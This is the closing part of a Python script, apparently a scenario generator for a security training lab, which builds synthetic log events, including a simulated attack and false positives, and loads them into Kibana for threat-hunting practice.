"""


def main():
    print(f"ARTEX scenario generator  seed={SEED}  T0={iso(T0)}")
    days, php_of = build_noise()
    build_attack(php_of)
    build_false_positives(days)
    cutoff = iso(NOW)
    EVENTS[:] = sorted((e for e in EVENTS if e["@timestamp"] <= cutoff), key=lambda e: e["@timestamp"])
    counts = {}
    for e in EVENTS:
        counts[e["event"]["module"]] = counts.get(e["event"]["module"], 0) + 1
    print(f"built {len(EVENTS)} events: {counts}")
    if DRY_RUN:
        print("DRY_RUN=1: nothing sent")
        return
    load_append()
    ensure_data_view()
    print(HUNTS)
    print("Done. Open Kibana > Discover, pick the BsidesLab data view, set the range to the last 7 days.")


if __name__ == "__main__":
    main()
